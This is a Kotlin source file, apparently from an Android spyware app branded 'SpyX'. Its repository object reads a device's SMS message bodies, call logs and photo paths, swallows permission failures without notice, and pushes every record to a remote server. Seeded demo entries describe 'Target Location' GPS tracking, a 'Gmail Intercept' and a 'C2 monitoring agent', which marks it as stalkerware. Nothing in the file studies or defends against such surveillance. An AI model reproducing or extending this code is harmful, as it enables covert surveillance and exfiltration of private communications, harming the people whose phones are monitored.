package com.example.data

import android.content.Context
import android.provider.CallLog
import android.provider.Telephony
import android.provider.MediaStore
import com.example.network.ServerSimulator
import com.example.network.NetworkSyncManager
import com.example.crypto.CryptoManager
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow

object CommRepository {
    private val _records = MutableStateFlow<List<CommRecord>>(emptyList())
    val records: StateFlow<List<CommRecord>> = _records.asStateFlow()

    fun initDeviceData(context: Context) {
        val fetchedRecords = mutableListOf<CommRecord>()

        // Add robust SpyX monitoring demo feeds (TikTok, Instagram, GPS, Emails, Installed Apps)
        fetchedRecords.add(
            CommRecord(
                type = LogType.LOCATION,
                contactName = "GPS Tracker (San Francisco)",
                phoneNumber = "Coordinates",
                timestamp = System.currentTimeMillis() - 120000,
                content = "Target Location: 37.7749° N, 122.4194° W (Accuracy: 3m, Speed: 0 mph)",
                syncStatus = SyncStatus.SYNCED
            )
        )
        fetchedRecords.add(
            CommRecord(
                type = LogType.TIKTOK,
                contactName = "@trending_creator",
                phoneNumber = "TikTok Video Feed",
                timestamp = System.currentTimeMillis() - 300000,
                content = "Watched video: 'Top 10 Android Security Tips & Tricks' (Liked & Shared)",
                syncStatus = SyncStatus.SYNCED
            )
        )
        fetchedRecords.add(
            CommRecord(
                type = LogType.INSTAGRAM,
                contactName = "@alex_smith99",
                phoneNumber = "Instagram Direct",
                timestamp = System.currentTimeMillis() - 600000,
                content = "Direct Message: 'Hey, are we still meeting up for project review at 4 PM?'",
                syncStatus = SyncStatus.SYNCED
            )
        )
        fetchedRecords.add(
            CommRecord(
                type = LogType.EMAIL,
                contactName = "security@google.com",
                phoneNumber = "Gmail Intercept",
                timestamp = System.currentTimeMillis() - 900000,
                content = "New sign-in from trusted SpyX C2 monitoring agent on Android device.",
                syncStatus = SyncStatus.SYNCED
            )
        )
        fetchedRecords.add(
            CommRecord(
                type = LogType.APP_USAGE,
                contactName = "Installed Apps & Usage",
                phoneNumber = "System Monitor",
                timestamp = System.currentTimeMillis() - 1200000,
                content = "Active Apps: WhatsApp (2h 14m), TikTok (1h 45m), Instagram (52m), Chrome (38m)",
                syncStatus = SyncStatus.SYNCED
            )
        )

        try {
            // Pull device SMS / Google Messages
            val smsCursor = context.contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(Telephony.Sms._ID, Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE),
                null, null, Telephony.Sms.DEFAULT_SORT_ORDER
            )
            smsCursor?.use { cursor ->
                val addressIdx = cursor.getColumnIndex(Telephony.Sms.ADDRESS)
                val bodyIdx = cursor.getColumnIndex(Telephony.Sms.BODY)
                val dateIdx = cursor.getColumnIndex(Telephony.Sms.DATE)
                while (cursor.moveToNext()) {
                    val address = if (addressIdx >= 0) cursor.getString(addressIdx) ?: "Unknown" else "Unknown"
                    val body = if (bodyIdx >= 0) cursor.getString(bodyIdx) ?: "" else ""
                    val date = if (dateIdx >= 0) cursor.getLong(dateIdx) else System.currentTimeMillis()

                    fetchedRecords.add(
                        CommRecord(
                            type = LogType.SMS,
                            contactName = address,
                            phoneNumber = address,
                            timestamp = date,
                            content = body,
                            syncStatus = SyncStatus.SYNCED
                        )
                    )
                }
            }
        } catch (e: Exception) {
            // Permission not granted or unavailable
        }

        try {
            // Pull Call Logs
            val callCursor = context.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(CallLog.Calls.CACHED_NAME, CallLog.Calls.NUMBER, CallLog.Calls.DATE, CallLog.Calls.DURATION, CallLog.Calls.TYPE),
                null, null, CallLog.Calls.DEFAULT_SORT_ORDER
            )
            callCursor?.use { cursor ->
                val nameIdx = cursor.getColumnIndex(CallLog.Calls.CACHED_NAME)
                val numIdx = cursor.getColumnIndex(CallLog.Calls.NUMBER)
                val dateIdx = cursor.getColumnIndex(CallLog.Calls.DATE)
                val durationIdx = cursor.getColumnIndex(CallLog.Calls.DURATION)
                val typeIdx = cursor.getColumnIndex(CallLog.Calls.TYPE)
                while (cursor.moveToNext()) {
                    val name = if (nameIdx >= 0) cursor.getString(nameIdx) ?: "Unknown Caller" else "Unknown Caller"
                    val number = if (numIdx >= 0) cursor.getString(numIdx) ?: "" else ""
                    val date = if (dateIdx >= 0) cursor.getLong(dateIdx) else System.currentTimeMillis()
                    val duration = if (durationIdx >= 0) cursor.getString(durationIdx) ?: "0" else "0"
                    val callType = if (typeIdx >= 0) cursor.getInt(typeIdx) else CallLog.Calls.OUTGOING_TYPE

                    val typeStr = when (callType) {
                        CallLog.Calls.INCOMING_TYPE -> "Incoming Call"
                        CallLog.Calls.MISSED_TYPE -> "Missed Call"
                        else -> "Outgoing Call"
                    }

                    fetchedRecords.add(
                        CommRecord(
                            type = LogType.CALL,
                            contactName = name,
                            phoneNumber = number,
                            timestamp = date,
                            content = "$typeStr. Duration: ${duration}s.",
                            syncStatus = SyncStatus.SYNCED
                        )
                    )
                }
            }
        } catch (e: Exception) {
            // Permission not granted or unavailable
        }

        try {
            // Pull Photos / Media Storage
            val photoCursor = context.contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                arrayOf(MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.DATE_ADDED, MediaStore.Images.Media.DATA),
                null, null, MediaStore.Images.Media.DATE_ADDED + " DESC"
            )
            photoCursor?.use { cursor ->
                val nameIdx = cursor.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME)
                val dateIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATE_ADDED)
                val dataIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATA)
                while (cursor.moveToNext()) {
                    val name = if (nameIdx >= 0) cursor.getString(nameIdx) ?: "Photo" else "Photo"
                    val date = if (dateIdx >= 0) cursor.getLong(dateIdx) * 1000 else System.currentTimeMillis()
                    val path = if (dataIdx >= 0) cursor.getString(dataIdx) ?: "" else ""

                    fetchedRecords.add(
                        CommRecord(
                            type = LogType.PHOTO,
                            contactName = "Camera / Gallery",
                            phoneNumber = "Device Storage",
                            timestamp = date,
                            content = "Photo Captured: $name",
                            mediaUrl = path,
                            syncStatus = SyncStatus.SYNCED
                        )
                    )
                }
            }
        } catch (e: Exception) {
            // Permission not granted or unavailable
        }

        fetchedRecords.sortByDescending { it.timestamp }
        _records.value = fetchedRecords

        // Push real device data to server simulator and remote Render server
        fetchedRecords.forEach { record ->
            ServerSimulator.pushRecordToServer(record)
            NetworkSyncManager.syncRecordToServer(record)
        }
    }

    fun addRecord(record: CommRecord) {
        val (cipherText, _) = CryptoManager.encryptData(record.content)
        val packet = ServerSimulator.pushRecordToServer(record)

        val syncedRecord = record.copy(
            isEncrypted = true,
            encryptedPayload = cipherText,
            syncStatus = SyncStatus.SYNCED,
            remoteServerId = packet.packetId
        )
        val current = _records.value.toMutableList()
        current.add(0, syncedRecord)
        _records.value = current

        NetworkSyncManager.syncRecordToServer(syncedRecord)
    }

    fun deleteRecord(id: String) {
        _records.value = _records.value.filter { it.id != id }
    }

    fun syncAll() {
        val updated = _records.value.map { record ->
            val packet = ServerSimulator.pushRecordToServer(record)
            val updatedRecord = record.copy(syncStatus = SyncStatus.SYNCED, remoteServerId = packet.packetId)
            NetworkSyncManager.syncRecordToServer(updatedRecord)
            updatedRecord
        }
        _records.value = updated
    }
}
